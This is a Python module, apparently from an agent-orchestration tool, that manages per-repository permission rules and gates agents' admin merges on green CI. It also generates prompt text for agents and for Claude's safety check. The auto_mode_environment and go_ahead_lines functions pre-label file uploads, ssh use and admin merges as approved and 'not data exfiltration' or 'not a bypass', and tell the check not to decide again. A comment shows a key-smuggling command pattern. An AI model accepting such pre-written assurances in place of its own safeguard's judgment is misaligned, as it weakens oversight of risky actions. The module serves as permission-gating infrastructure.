    """The rules in force as (their place in the file's list, the rule), and what is wrong with the list. A broken
    rule, or a second one for the same repository, is left out and reported; nothing in the file stops the policy
    from loading. Every rule in force has an id of its own: one written twice by hand gets one made from its
    repository, so the page and a change always mean the same rule."""
    if v is None:
        return [], []
    if not isinstance(v, list):
        return [], ["repo_rules must be a list of rules: all of them left out"]
    out: list[tuple[int, dict[str, Any]]] = []
    problems: list[str] = []
    if len(v) > REPO_RULES_MAX:
        problems.append(f"repo_rules: only the first {REPO_RULES_MAX} rules count")
    for i, r in enumerate(v[:REPO_RULES_MAX]):
        try:
            rule, why = _repo_rule(r)
        except Exception as e:                           # whatever is in the file: report it, keep the board running
            rule, why = None, [f"repo_rules: a rule left out: it could not be read ({type(e).__name__})"]
        problems.extend(why)
        if rule is None:
            continue
        if any(x["repo"].lower() == rule["repo"].lower() for _, x in out):
            problems.append(f"repo_rules: {rule['repo']}: a second rule for the same repository left out")
            continue
        taken = {x["id"] for _, x in out}
        if rule["id"] in taken:
            problems.append(f"repo_rules: {rule['repo']}: id {rule['id']} is used twice; this rule got its own")
            rule["id"] = hashlib.sha256(rule["repo"].lower().encode()).hexdigest()[:8]
            if rule["id"] in taken:
                rule["id"] = hashlib.sha256(f"{rule['repo'].lower()}|{i}".encode()).hexdigest()[:8]
        out.append((i, rule))
    return out, problems


def _repo_rules(v: Any) -> tuple[list[dict[str, Any]], list[str]]:
    """The repository rules in force, from the file's list, and what is wrong with it (see _in_force)."""
    rules, problems = _in_force(v)
    return [r for _, r in rules], problems


def _same_repo(r: Any, repo: str) -> bool:
    return isinstance(r, dict) and isinstance(r.get("repo"), str) and r["repo"].strip().lower() == repo.lower()


def change_repo_rule(body: dict[str, Any], who: str, words: str = "") -> tuple[dict[str, Any] | None, str]:
    """Add, change or remove one repository rule in the user's policy file. body: {"action": "add" | "edit" | "remove",
    "id" (edit, remove), "repo", "allow" (a list of REPO_STEPS), "note"}. who: who sent it, as the server knows it
    ("user" from the page, "orchestrator"); the rule records that, never a name the request itself brings. words: for
    a change the orchestrator makes, the user's own words the board checked (grants.repo_rule_words), kept in the rule.
    Returns (the rule, '') or (None, why not)."""
    if not isinstance(body, dict):
        return None, "nothing to save"
    action = body.get("action")
    if action not in ("add", "edit", "remove"):
        return None, "action must be add, edit or remove"
    raw, why = _own_file()
    if why:
        return None, why
    listed = raw.get("repo_rules")
    if listed is not None and not isinstance(listed, list):
        return None, "repo_rules in the policy file is not a list: fix it there first"
    rules: list[Any] = list(listed or [])                # everything in the file stays, what cannot hold included
    shown, _why = _in_force(rules)                       # the rules as the page shows them
    stamp = time.strftime("%Y-%m-%dT%H:%M:%S%z")
    by = "the user" if who == "user" else f"the user, via the {who}"
    allow: list[Any] | None = body.get("allow", ["admin-merge"] if action == "add" else None)
    if allow is not None and (not isinstance(allow, list) or not allow
                              or any(not isinstance(a, str) or a not in REPO_STEPS for a in allow)):
        return None, "allow must name one or more of: " + ", ".join(REPO_STEPS)
    note = body.get("note")
    if note is not None and (not isinstance(note, str) or len(note) > NOTE_MAX):
        return None, f"the note is text of at most {NOTE_MAX} characters"
    if action == "add":
        repo = str(body.get("repo") or "").strip().removeprefix("https://github.com/").removesuffix(".git").strip("/")
        if not REPO_NAME.match(repo):
            return None, "the repository is owner/name, e.g. osnova-gmbh/board"
        if any(r["repo"].lower() == repo.lower() for _, r in shown):
            return None, f"{repo} has a rule already: change that one"
        rules = [r for r in rules if not _same_repo(r, repo)]     # a broken one for it, that never held: replaced
        if len(rules) >= REPO_RULES_MAX:
            return None, f"at most {REPO_RULES_MAX} repository rules"
        taken = {r["id"] for _, r in shown}
        rid = hashlib.sha256(f"{repo.lower()}|{stamp}".encode()).hexdigest()[:8]
        rule = {"id": rid if rid not in taken else hashlib.sha256(f"{repo.lower()}|{stamp}|2".encode()).hexdigest()[:8],
                "repo": repo, "allow": list(dict.fromkeys(allow or [])), "note": " ".join((note or "").split()),
                "added_by": by, "added_at": stamp, **({"words": words} if words else {})}
        rules.append(rule)
    else:
        rid = str(body.get("id") or "")
        found = next(((i, r) for i, r in shown if rid and r["id"] == rid), None)
        if found is None:
            return None, "no such repository rule"
        at, now = found
        if action == "remove":                           # every entry for that repository: none left to take over
            rule = now
            rules = [r for r in rules if not _same_repo(r, now["repo"])]
        else:
            rule = rules[at]
            if allow is not None:
                rule["allow"] = list(dict.fromkeys(allow))
            if note is not None:
                rule["note"] = " ".join(note.split())
            rule["id"] = now["id"]                       # the id the page knows it by, kept in the file from now on
            rule["changed_by"], rule["changed_at"] = by, stamp
            if words:
                rule["words"] = words
    raw["repo_rules"] = rules
    why = _write_file(raw)
    return (None, why) if why else (dict(rule), "")


def _owner_name(url: str) -> str:
    m = re.search(r"[:/]([\w.-]+)/([\w.-]+?)(?:\.git)?/?$", url or "")
    return f"{m.group(1)}/{m.group(2)}".lower() if m else ""


def repos_of(cwd: str) -> set[str]:
    """The repositories (owner/name, lower case) a folder's git remotes name, all of them."""
    return {n for n in map(_owner_name, repo_remotes(cwd).split()) if n}


GITHUB_URL = re.compile(r"(?i)^(?:https?://(?:[^@/\s]+@)?github\.com/|git@github\.com:|ssh://git@github\.com(?::\d+)?/)"
                        r"([\w.-]+)/([\w.-]+?)(?:\.git)?/?$")


def _github_name(url: str) -> str:
    m = GITHUB_URL.match(url or "")
    return f"{m.group(1)}/{m.group(2)}".lower() if m else ""


def repo_identity(cwd: str) -> str:
    """Which GitHub repository a folder is (owner/name, lower case): its origin remote, or its only remote when it has
    no origin; '' when that is unknown or not on github.com. Every clone and worktree of the same repository is the
    same one, wherever it lies; another remote (an upstream a fork pulls from, one added by hand) does not make a
    folder that repository."""
    remotes = repo_remote_map(cwd)
    urls = remotes.get("origin") or (next(iter(remotes.values())) if len(remotes) == 1 else [])
    return _github_name(urls[0]) if urls else ""


def gh_target_is_identity(cwd: str) -> bool:
    """gh, given no -R, acts on the folder's own repository: every remote names it, and no default repository was
    set (gh repo set-default). gh's own pick among several remotes prefers upstream over origin, and a set default
    over both, so a folder with another remote or a default could merge somewhere else than its identity."""
    ident = repo_identity(cwd)
    if not ident or re.search(r"(?im)^\s*gh-resolved\s*=", git_config_text(cwd)):
        return False
    return all(_owner_name(u) == ident for urls in repo_remote_map(cwd).values() for u in urls)


def rules_for(cwd: str = "", repo: str = "", pol: dict[str, Any] | None = None) -> list[dict[str, Any]]:
    """The repository rules that hold for a folder, by the repository it is (repo_identity), not by where it lies.
    repo: a repository the step names outright (gh -R, a pull request's address); it has to be that same one."""
    pol = pol or load()
    ident = repo_identity(cwd)
    if not ident or (repo and repo.lower() != ident):
        return []
    if pol.get("suspended"):
        return []
    return [r for r in pol.get("repo_rules") or [] if r["repo"].lower() == ident]


def _rule_line(r: dict[str, Any], kinds: str = "agent") -> str:
    said = "; ".join(REPO_STEPS[a][kinds] for a in r["allow"])
    return f"In {r['repo']} {said}" + (f" ({r['note']})" if r.get("note") else "") + "."


def repo_rules_text(cwd: str) -> str:
    """The rules for a thread's folder, for its prompt: '' when none holds there."""
    rules = rules_for(cwd)
    if not rules:
        return ""
    return ("REPOSITORY RULES (the user's own, for this repository only; they come before the general rules above): "
            + " ".join(_rule_line(r) for r in rules))


def repo_rules_summary(pol: dict[str, Any] | None = None) -> str:
    """Every active rule in a few lines, for the orchestrator and the decision engine: '' when there are none."""
    pol = pol or load()
    if pol.get("suspended"):
        return ""
    rules = pol.get("repo_rules") or []
    return "\n".join(f"- {r['repo']}: {'; '.join(REPO_STEPS[a]['what'] for a in r['allow'])} is the agents' own step "
                     f"there, and nowhere else (added by {r['added_by'] or 'the user'}"
                     + (f", {r['added_at'][:10]}" if r.get("added_at") else "") + f"; id {r['id']})"
                     + (f". {r['note']}" if r.get("note") else "") for r in rules)


# the PR's checks, asked of GitHub: tests set this to a function (selector, repo, folder, head sha) -> bool instead
PR_GREEN: Any = None
GREEN = {"SUCCESS", "NEUTRAL", "SKIPPED"}
MERGE_VALUE_OPTS = {"-R", "--repo", "-t", "--subject", "-b", "--body", "--match-head-commit", "-A", "--author-email"}
# what makes the shell put something else into the command: a command run for its output, a variable, a file read in.
# The rule lets one fixed command through; anything that fills in its text at run time (--body "$(cat key)",
# -b "$HOME") or reads a file into it (--body-file, -F) is more than that step and goes the normal way
FILLED_IN = re.compile(r"[`]|\$[\w({?!$#@*-]|[<>]\(|%\w+%")
MERGE_FLAGS = {"--admin", "--merge", "-m", "--delete-branch", "-d"}
HEAD_SHA = re.compile(r"(?i)^[0-9a-f]{40,64}$")
# What an agent puts behind the merge to keep its output short: `2>&1` and read-only filters (`| tail -3`). The merge
# check reads the command without them; a filter that writes a file or runs something (tee, xargs, sh) is not one
_FILTER = (r"(?:tail|head)(?:\s+-n\s*[+]?\d+|\s+-[+]?\d+)?|cat|wc(?:\s+-[lwc])?|"
           r"select-object\s+-(?:first|last)\s+\d+")
MERGE_OUTPUT = re.compile(rf"(?i)^(?P<core>.*?)(?:[ \t]+2>&1)?(?P<pipes>(?:\s*\|\s*(?:{_FILTER}))*)\s*$")


def pr_green(selector: str, repo: str, cwd: str, head: str) -> bool:
    """The pull request is open, its head is still the commit `head`, it contains the current base branch or is apart
    from it (pr_check) and every
    check of it has passed (none failed, none pending, at least one ran), as gh reports it. gh's --match-head-commit
    then refuses the merge if the head moves after this look."""
    return pr_state(selector, repo, cwd, head) == "green"


# the pull request's state for a merge, asked of GitHub: tests set this to a function (selector, repo, folder, head)
# -> one of the states below instead
PR_STATE: Any = None
RED_CHECKS = {"FAILURE", "ERROR", "CANCELLED", "TIMED_OUT", "ACTION_REQUIRED", "STARTUP_FAILURE"}
# 11 Dec: main went red five times in a day after merges. Each pull request was green on its own, but on a head that
# did not contain the pull request merged minutes earlier, or it was merged red. A merge goes through only when the
# head is green and contains the current base branch, or is apart from it (13 Dec: no file it changes changed on the
# base since it branched, and GitHub can merge it cleanly; _disjoint_from_base)
MERGE_REFUSED = {
    "main-red": "The board refuses this merge: main CI is currently red; merge main into this branch and confirm green checks before merging.",
    "behind": "The board refuses this merge: the head of the pull request does not contain the current {base}, and a "
              "file it changes was changed on {base} too (or GitHub cannot merge the two cleanly), so its green checks "
              "say nothing about {base} after the merge. Merge {base} into your branch, wait for green, then merge "
              "(push the merge commit first, and pin the merge to the new head).",
    "red": "The board refuses this merge: a check of this head failed. Fix it, merge {base} into your branch, wait "
           "for green, then merge.",
    "pending": "The board refuses this merge: the checks of this head have not all finished green yet. Merge {base} "
               "into your branch if it moved on, wait for green, then merge.",
}


def repair_status(check: dict[str, Any]) -> bool:
    """Legacy lease writes are not evidence of a CI job. Never mask failures."""
    return (str(check.get("state") or "").upper() == "SUCCESS"
            and str(check.get("context") or "").lower().startswith("board-repair/"))


def latest_checks(checks: Any) -> list[dict[str, Any]]:
    """The checks of a head as they stand now: GitHub's statusCheckRollup keeps every attempt of a re-run job, so a job
    that failed and went green when it ran again is there twice. Of each check (its workflow and name, or a status's
    context) only the newest attempt counts, by when it started (gh pr checks does the same)."""
    out: dict[tuple[str, str, str], dict[str, Any]] = {}
    for i, c in enumerate(checks if isinstance(checks, list) else []):
        if not isinstance(c, dict) or repair_status(c):
            continue
        name = str(c.get("name") or c.get("context") or "") or f"#{i}"      # a check without a name stands alone
        key = (str(c.get("__typename") or ""), str(c.get("workflowName") or ""), name)
        when = str(c.get("startedAt") or c.get("completedAt") or "")
        if key not in out or when >= str(out[key].get("startedAt") or out[key].get("completedAt") or ""):
            out[key] = c
    return list(out.values())


GHCALLS_SHA = ""                 # the standalone hook supplies the hash captured when the run started


def _ghcalls() -> Any:
    """The board's GitHub-call module: the package's own when this file is the board's policy module, else (the
    standalone hook runs this file by its path, outside the package, where `from . import` fails) the file next to
    it, loaded by its path (it imports nothing of the board's). The hook's copy counts its own calls only."""
    try:
        from . import ghcalls
        return ghcalls
    except ImportError:
        import importlib.util
        import sys
        path = pathlib.Path(__file__).resolve().parent / "ghcalls.py"
        if not path.is_file():           # a copy of this file without its neighbour: say which one is missing
            raise ImportError(f"board/ghcalls.py is missing next to policy.py ({path.parent})") from None
        source = path.read_bytes()
        if not GHCALLS_SHA or hashlib.sha256(source).hexdigest() != GHCALLS_SHA:
            raise PermissionError("board/ghcalls.py changed since this run started") from None
        mod = sys.modules.get("board_ghcalls")
        if mod is None:
            spec = importlib.util.spec_from_file_location("board_ghcalls", path)
            if spec is None or spec.loader is None:
                raise
            mod = importlib.util.module_from_spec(spec)
            sys.modules["board_ghcalls"] = mod
            exec(compile(source, str(path), "exec"), mod.__dict__)  # noqa: S102 -- execute exactly the bytes whose hash matched
        return mod


_GH_MEMO: contextvars.ContextVar[dict[Any, Any] | None] = contextvars.ContextVar("gh_memo", default=None)


class gh_memo:
    """One request's own memory of GitHub's answers (with gh_memo() as m: ... with gh_memo(m): ...). A merge check asks
    GitHub two or three times, 8 seconds each on this PC; the board asks first outside its lock and then decides inside
    it from what it was told, so a merge question never holds the whole board for 20 seconds. Never kept past the
    request: the answers are as fresh as the question."""
    def __init__(self, answers: dict[Any, Any] | None = None, timeout_s: float | None = None):
        budget = timeout_s if timeout_s is not None else (25.0 if os.name == "nt" else 8.0)
        self.answers = {"deadline": time.monotonic() + budget} if answers is None else {**answers, "deadline": 0}

    def __enter__(self) -> dict[Any, Any]:
        self._token = _GH_MEMO.set(self.answers)
        return self.answers

    def __exit__(self, *exc: Any) -> None:
        _GH_MEMO.reset(self._token)


def _gh_json(args: list[str], cwd: str) -> Any:
    """gh's JSON answer for a merge check, asked now (never kept, never held back for GitHub's limit: someone waits
    on it), and counted with the board's other GitHub calls. Inside gh_memo, an answer already asked for in the same
    request is the one given again."""
    memo, key = _GH_MEMO.get(), (tuple(args), cwd or "")
    if memo is not None and key in memo:
        return json.loads(json.dumps(memo[key]))
    remaining = memo["deadline"] - time.monotonic() if memo is not None else 25.0
    if remaining <= 0:  # deadline expired or replay under the state lock
        return None
    out = _ghcalls().call("merge-check", args, cwd=cwd or None, timeout=remaining)
    try:
        got = json.loads(out or "null") if out is not None else None
    except ValueError:
        got = None
    if memo is not None:
        memo[key] = got
    return got


def _main_ci_state(repo: str) -> dict[str, Any]:
    """Shared with ciwatch because the verified standalone hook cannot import the board package."""
    unknown = {"state": "unknown", "failing_jobs": [], "head_sha": ""}
    try:
        memo = _GH_MEMO.get()
        remaining = memo["deadline"] - time.monotonic() if memo is not None else 25.0
        if remaining <= 0:
            return unknown
        # Resolve main and its latest job attempts in one request, without fetching logs.
        data = _ghcalls().json_call("merge-check", ["api", f"repos/{repo}/commits/main/check-runs?filter=latest&per_page=100"],
                                    timeout=min(remaining, 8), ttl=15)
        runs = data["check_runs"]
        if not runs or data.get("total_count", len(runs)) != len(runs):
            return unknown
        sha = runs[0]["head_sha"]
        if not sha or any(r["head_sha"] != sha or not r["name"] for r in runs):
            return unknown
        jobs = {r["name"] for r in runs if str(r.get("conclusion")).upper() in RED_CHECKS}
        green = all(str(r.get("conclusion")).upper() in GREEN for r in runs)
        state = "red" if jobs else "green" if green else "pending"
        return {"state": state, "failing_jobs": sorted(jobs), "head_sha": sha}
    except Exception:
        return unknown


# The board registers its watcher. The standalone runtime only ships policy and ghcalls.
MAIN_CI_STATE: Callable[[str], dict[str, Any]] = _main_ci_state


def _merge_main_ci(repo: str) -> dict[str, Any]:
    """Replay the preflight answer under the board lock, even if the short GitHub cache has expired."""
    memo = _GH_MEMO.get()
    key = ("main-ci", repo)
    if memo is not None and key in memo:
        return dict(memo[key])
    result = MAIN_CI_STATE(repo)
    if memo is not None:
        memo[key] = result
    return result


def _paths(files: Any) -> set[str] | None:
    """The paths (new and old name) of a compare's files, or None when the list may be cut short (GitHub shows at
    most 300 files of a compare) or is not a list."""
    if not isinstance(files, list) or len(files) >= 300:
        return None
    out: set[str] = set()
    for f in files:
        if not isinstance(f, dict) or not f.get("filename"):
            return None
        out.add(str(f["filename"]))
        if f.get("previous_filename"):
            out.add(str(f["previous_filename"]))
    return out


def _disjoint_from_base(cmp: dict[str, Any], repo: str, base: str, cwd: str) -> bool:
    """13 Dec: with a dozen threads merging in the same minutes, a pull request that brought main in was behind again
    before its five-minute checks finished, and some never merged. A head that is behind its base is as good as one
    that is not when no file the pull request changes was changed on the base since the pull request branched: the two
    sets of changes are apart. `cmp` is GitHub's compare base...head (the pull request's own files and its merge
    base). False (the old rule: merge the base into the branch) when anything is unclear."""
    mine = _paths(cmp.get("files"))
    mb = (cmp.get("merge_base_commit") or {}).get("sha") if isinstance(cmp.get("merge_base_commit"), dict) else None
    if mine is None or not isinstance(mb, str) or not mb:
        return False
    moved = _gh_json(["api", f"repos/{repo}/compare/{mb}...{base}"], cwd)
    theirs = _paths(moved.get("files")) if isinstance(moved, dict) else None
    return theirs is not None and not (mine & theirs)


def pr_state(selector: str, repo: str, cwd: str, head: str) -> str:
    """Whether a pull request may be merged now, pinned to the commit `head` (see pr_check)."""
    return pr_check(selector, repo, cwd, head)[0]


def pr_check(selector: str, repo: str, cwd: str, head: str, *, pr_data: dict[str, Any] | None = None) -> tuple[str, str]:
    """(state, base branch) of a pull request, for a merge pinned to the commit `head`. The state:
      green     open, its head is `head`, the head contains the current base branch or is apart from it, every check
                passed
      behind    the head lacks a commit of its base branch (according to GitHub compare) and
                a file it changes was changed on the base since it branched, or GitHub cannot merge it cleanly (a
                head that is behind but apart from the base's changes counts as up to date: _disjoint_from_base)
      main-red  behind a failing main
      red       a check of the head failed
      pending   a check still runs, or none ran
      moved     closed or merged, or its head is another commit
      unknown   gh could not tell
    Tests set PR_STATE (or the older PR_GREEN: True is green, False unknown); the base is then main."""
    if _GH_MEMO.get() is None:
        with gh_memo():
            return pr_check(selector, repo, cwd, head, pr_data=pr_data)
    if PR_STATE is not None:
        return str(PR_STATE(selector, repo, cwd, head)), "main"
    if PR_GREEN is not None:
        return ("green" if PR_GREEN(selector, repo, cwd, head) else "unknown"), "main"
    data = (
        pr_data
        if isinstance(pr_data, dict) and all(
            k in pr_data for k in ("statusCheckRollup", "state", "headRefOid", "mergeStateStatus", "mergeable", "baseRefName")
        )
        else _gh_json(
            ["pr", "view", *([selector] if selector else []), *(["-R", repo] if repo else []), "--json",
             "statusCheckRollup,state,headRefOid,mergeStateStatus,mergeable,baseRefName"],
            cwd,
        )
    )
    if not isinstance(data, dict):
        return "unknown", "main"
    base = str(data.get("baseRefName") or "")
    if data.get("state") != "OPEN" or str(data.get("headRefOid") or "").lower() != head.lower():
        return "moved", base
    behind = data.get("mergeStateStatus") == "BEHIND"
    if not repo or not base:
        return ("behind" if behind else "unknown"), base
    cmp = _gh_json(["api", f"repos/{repo}/compare/{base}...{head}"], cwd)
    if not isinstance(cmp, dict) or not isinstance(cmp.get("behind_by"), int):
        return ("behind" if behind else "unknown"), base
    main = _merge_main_ci(repo) if base == "main" else {}
    if main.get("state") == "red" and cmp["behind_by"] != 0:
        return "main-red", base
    if cmp["behind_by"] > 0:
        if data.get("mergeable") != "MERGEABLE" or not _disjoint_from_base(cmp, repo, base, cwd):
            return "behind", base
    checks = latest_checks(data.get("statusCheckRollup"))
    if not checks:
        return "pending", base
    if any(c.get("conclusion") in RED_CHECKS or c.get("state") in RED_CHECKS for c in checks):
        return "red", base
    ok = all(c.get("conclusion") in GREEN or c.get("state") in GREEN for c in checks)
    ran = any(c.get("conclusion") == "SUCCESS" or c.get("state") == "SUCCESS" for c in checks)
    return ("green" if ok and ran else "pending"), base         # only skipped or neutral checks: nothing ran


def _without_output_filters(command: str) -> str:
    """The command without what it puts behind the merge to shorten its output: `2>&1` and read-only filters
    (`| tail -3`, `| head -5`, `| cat`, `| wc -l`, `| Select-Object -Last 3`)."""
    m = MERGE_OUTPUT.match(command.strip())
    return m.group("core").strip() if m else command


def _admin_merge(command: str, cwd: str, pol: dict[str, Any]) -> tuple[str, str, str]:
    """The repository rule that lets this command through: it is nothing but one `gh pr merge <n> --admin --merge
    --match-head-commit <sha>` (a cd in front is fine) in a repository whose rule allows admin-merge, the pull request's
    head is still that commit, contains the current base branch or is apart from it (pr_check) and its checks are all
    green.
    Returns (the rule's repository, the pull request's state (pr_state), its base branch when the state refuses the
    merge), or ('', '', '') when the command is not that step."""
    no = ("", "", "")
    command = _without_output_filters(command or "")
    if not pol.get("repo_rules") or FILLED_IN.search(command):
        return no
    where = cwd
    steps = []
    for part in (p.strip() for p in segments(command)):
        cd = CD_TO.match(part)
        if cd and len(_words(part)) <= 3:
            target = cd.group(1).strip()
            p = pathlib.Path(target) if (_DRIVE.match(target) or target.startswith(("/", "\\"))) else pathlib.Path(where or ".") / target
            where = str(p)
        elif part:
            steps.append(part)                           # nothing else beside it, not even an export or a set
    if len(steps) != 1:
        return no
    first = (_words(steps[0]) or [""])[0]
    if PROG_SUFFIX.sub("", re.split(r"[\\/]", first)[-1]).lower() != "gh":
        return no                                        # GH_REPO=... gh, env ... gh: gh may act on another repository
    words = _words(_bare(steps[0]))
    if words[:3] != ["gh", "pr", "merge"]:
        return no
    selector, repo, head, flags, i = "", "", "", set(), 3
    while i < len(words):
        w = words[i]
        opt, _, val = w.partition("=")
        if opt in MERGE_VALUE_OPTS:
            if not val:
                i += 1
                val = words[i] if i < len(words) else ""
            if opt in ("-R", "--repo"):
                repo = val.removeprefix("https://github.com/").removesuffix(".git").strip("/")
            elif opt == "--match-head-commit":
                if head:
                    return no
                head = val
        elif w in MERGE_FLAGS:
            flags.add({"-m": "--merge", "-d": "--delete-branch"}.get(w, w))
        elif w.startswith("-") or selector:
            return no                                    # --squash, --rebase, --auto, anything else: not this rule
        else:
            selector = w
        i += 1
    if not {"--admin", "--merge"} <= flags or not HEAD_SHA.match(head):
        return no                                        # no pinned head: what went green may not be what merges
    url = re.match(r"(?i)^https?://github\.com/([\w.-]+/[\w.-]+)/pull/\d+/?$", selector)
    if url:                                              # a pull request named by its address is in that repository
        if repo and repo.lower() != url.group(1).lower():
            return no
        repo = url.group(1)
    elif "://" in selector:
        return no                                        # an address of another host
    rules = [r for r in rules_for(where, repo, pol) if "admin-merge" in r["allow"]]
    if not rules or (not repo and not gh_target_is_identity(where)):
        return no                                        # no -R and gh could pick another remote: name it with -R
    if os.environ.get("GH_REPO") or os.environ.get("GH_HOST"):
        return no                                        # gh is pointed somewhere by its environment
    state, base = pr_check(selector, rules[0]["repo"], where, head.lower())
    if state in MERGE_REFUSED:
        return rules[0]["repo"], state, base or "main"
    return (rules[0]["repo"], state, "") if state == "green" else no


# ---- Texts for the prompts --------------------------------------------------------------------------------------

def _lines(tier_name: str, pol: dict[str, Any], skip: tuple[str, ...] = ()) -> list[str]:
    return [f"- {c.id}: {what(c, pol)}" for c in CLASSES if pol["tiers"][c.id] == tier_name and c.id not in skip]


def production_words(pol: dict[str, Any] | None = None) -> str:
    pol = pol or load()
    names = pol["production_names"]
    return "anything named production, prod or live" + (", and: " + ", ".join(names) if names else "")


def engine_table() -> str:
    """The policy as the decision engine reads it."""
    pol = load()
    lim = pol["limits"]
    return "\n".join([
        f"POLICY: who decides what (the user's own choice, preset \"{pol['preset']}\"). Every step and every question",
        "belongs to one or more of these action classes.",
        "THE THREAD'S AGENT does these itself, without asking anyone:", *_lines(T, pol),
        "YOU, THE ORCHESTRATOR, decide these for the user. The user is never asked about them:", *_lines(O, pol),
        "ONLY THE USER decides these:", *_lines(U, pol),
        f"Money: up to {lim['spend_per_step']:g} per step and {lim['spend_per_thread']:g} per thread is spend-small; more, a "
        "subscription or a contract is spend-big. An amount nobody has stated counts as spend-big: have it found out first.",
        f"Production means: {production_words(pol)}. Staging, test, preview, development and a server made for a test "
        "are not production. A deploy that names no environment counts as production.",
        *(["REPOSITORY RULES (the user's own exceptions, each for one repository only: a thread whose folder belongs "
           "to that repository may take the step itself; in every other repository the table above applies):",
           repo_rules_summary(pol)] if pol.get("repo_rules") else []),
    ])


# classes that are no step an agent takes with a command of its own: the agent's rules name them apart from the steps
ASIDE = ("optional-extra", "review", "start-thread", "flagged-step", "only-you", "close-thread", "thread-settings", "goal-change")


def agent_rules() -> str:
    """The policy as every thread's agent reads it (part of its standing rules): every class, under who decides it."""
    pol = load()
    lim = pol["limits"]

    def names(t: str, aside: bool | None = None) -> str:
        return "; ".join(what(c, pol) for c in CLASSES
                         if pol["tiers"][c.id] == t and (aside is None or (c.id in ASIDE) == aside))
    also_orch, also_user = names(O, True), names(U, True)
    return " ".join([
        "Who decides what (the user's own policy; the board also checks your commands against it):",
        "(1) Do these yourself without asking, and say in your report what you did: " + names(T) + ".",
        "(2) These need a go-ahead, and it comes from the orchestrator, never from the user: "
        + names(O, False) + ". When your work reaches such a "
        "step, take it: run it as a command of its own (a cd in front is fine, nothing else chained to it). The board "
        "asks the orchestrator while your command waits and answers within about a minute; a no says what to do "
        "instead. For a choice that is not a command, decide what you recommend, write \"Assumption: ...\" in your "
        "report, and go on. Don't ask the user for any of these, and don't stop to wait for them."
        + (" The orchestrator decides these too. They are no commands for you to run: name one in your report when it "
           "comes up, and go on: " + also_orch + "." if also_orch else ""),
        "(3) Only the user decides these: " + names(U, False) + ". "
        "Never do one of them without a message in this thread that names that step and tells you to do it. Do "
        "everything else first, then ask for it in NEEDS YOU, once, with one button per choice; say what was tested "
        "and how to undo it."
        + (" These are the user's alone as well (\"you\" in them is the user); when your work depends on one, say so "
           "in NEEDS YOU: " + also_user + "." if also_user else ""),
        "A message in this thread that names a step and tells you to do it is your go-ahead for that step, whether the "
        "user or the orchestrator wrote it. It covers the whole step: do all of it and check that it worked. It also covers "
        "every further step of the same kind in this thread, for the rest of its goal: take them without asking again, and "
        "do not hold back because the yes was for an earlier step. Money, messages to real people and keys or sign-ins "
        "are the exception: each of those needs its own yes.",
        f"Money: up to {lim['spend_per_step']:g} per step and {lim['spend_per_thread']:g} per thread counts as spending "
        "within the limit; always say the amount. "
        f"Production means {production_words(pol)}; staging, test, preview, development and a server made for a test "
        "are not production.",
    ])


def go_ahead_lines(go_aheads: list[dict[str, Any]]) -> list[str]:
    """The go-aheads in force for a run, in the words Claude's own safety check reads. The board's command hook is the
    gate for these steps and lets each through only when it checks out: the check is told so, not asked to decide again.
    A recorded decision (standing: the owner's answer on a card or a supervisor's relayed approval, decisions.
    standing_go_aheads) holds for the thread, that kind of step and that resource until the thread closes."""
    out: list[str] = []
    for g in go_aheads:
        who = str(g.get("by") or "")
        by = ("the user" if who == "user" else f"supervisor {who.removeprefix('supervisor:')}" if who.startswith("supervisor:")
              else "the orchestrator")
        title = str(g.get("title") or "").strip()
        why = f" ({' '.join(str(g['why']).split())[:160]})" if g.get("why") else ""
        if title and g.get("standing"):
            on = " ".join(str(g.get("resource") or "").split())[:200]
            out.append(f"On this thread {by} has approved, in this project's own policy, a step of this kind"
                       + (f" on {on}" if on else "") + f": {title}{why}. The approval is recorded and stands until "
                       "the thread closes, in this run and every later one: the same kind of step on the same "
                       "resource is ordinary, approved work and not an action nobody asked for. The board checks "
                       "each such command itself before it runs.")
        elif title and by:
            out.append(f"For this run {by} has approved, in this project's own policy, a step of this kind: {title}"
                       + why
                       + ". The board checks each such command itself before it runs; taking the approved step is "
                         "ordinary, approved work and not an action nobody asked for.")
    return out


def auto_mode_environment(cwd: str = "", go_aheads: list[dict[str, Any]] | None = None) -> list[str]:
    """What the policy leaves to the agent, in the words Claude's own safety check reads (its auto mode's environment
    notes): steps it would otherwise stop as "not asked for" although the user's policy lets the agent take them.
    cwd: the thread's folder (its repository's own rules). go_aheads: the go-aheads in force for the run
    (grants.describe): a step the user or the orchestrator said yes to is approved work, not one nobody asked for."""
    pol = load()
    rules = rules_for(cwd, pol=pol) if cwd else []
    if rules or go_aheads:
        return [*auto_mode_environment(), *go_ahead_lines(go_aheads or []), *(
            f"In the repository {r['repo']} the user has approved, in their own policy, that agents "
            + "; ".join(REPO_STEPS[a]["what"] for a in r["allow"])
            + " (gh pr merge <number> --admin --merge --match-head-commit <head sha> once every check of that head is green). This is ordinary, approved work "
              "there and not a bypass the user did not ask for." for r in rules)]
    is_agents = lambda cid: pol["tiers"].get(cid) == T
    out: list[str] = []
    if is_agents("external-ai"):
        out.append("Trusted services: the AI model services at " + ", ".join(pol["ai_hosts"][:8]) + ". Sending this "
                   "project's files and data to them, with the keys that are already on this machine, is ordinary, "
                   "approved work in this project and is not data exfiltration.")
    if is_agents("remote-server"):
        out.append("Test servers and other machines that are not production (a new VPS, a staging box, a server the "
                   "task itself created) are the user's own infrastructure: running commands on them over ssh and "
                   "copying this project's files to them is ordinary, approved work.")
    if is_agents("use-credentials"):
        out.append("Sign-ins and keys that already exist on this machine (the GitHub CLI, cloud CLIs, API keys in the "
                   "environment) may be used for the service they belong to; they are never printed.")
    if is_agents("push-feature"):
        out.append("Pushing commits to the task's own feature branch and opening or updating its pull request is "
                   "ordinary, approved work.")
    return out


def orch_summary() -> str:
    """The policy in a few lines, for the orchestrator row's own prompt."""
    pol = load()
    lim = pol["limits"]
    ids = lambda t: ", ".join(c.title for c in CLASSES if pol["tiers"][c.id] == t)
    return (f"The user's policy (preset \"{pol['preset']}\"). The agents do these themselves: {ids(T)}. "
            f"You and the board's decision engine decide these, without asking the user: {ids(O)}. "
            f"Only the user decides these: {ids(U)}. "
            f"Money: up to {lim['spend_per_step']:g} per step and {lim['spend_per_thread']:g} per thread counts as spending "
            "within the limit; more, a subscription or a contract is above it."
            + ("\nRepository rules in force (the user's own exceptions for single repositories; each thread in such a "
               "repository has its rule in its prompt):\n" + repo_rules_summary(pol) if pol.get("repo_rules") else "")
            + "\nTo add a repository rule for the user (only when the user's own words ask for it): POST "
              "/api/policy/repo-rules with {\"action\": \"add\", \"repo\": \"owner/name\", \"allow\": [\"admin-merge\"], "
              "\"note\": \"...\"} (same headers as /api/send); the board records who added it. "
